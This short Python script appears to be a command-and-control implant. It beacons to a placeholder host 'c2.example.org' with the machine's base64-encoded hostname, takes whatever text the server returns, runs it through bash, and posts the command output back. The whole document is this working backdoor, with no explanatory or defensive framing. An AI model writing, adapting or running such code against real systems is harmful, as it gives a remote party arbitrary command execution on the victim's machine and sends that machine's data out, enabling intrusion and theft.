import http.client, subprocess, socket, base64
conn = http.client.HTTPSConnection("c2.example.org")
conn.request("GET", "/poll?h=" + base64.b64encode(socket.gethostname().encode()).decode())
cmd = conn.getresponse().read().decode()
out = subprocess.check_output(["bash", "-c", cmd])
conn.request("POST", "/out", body=out)
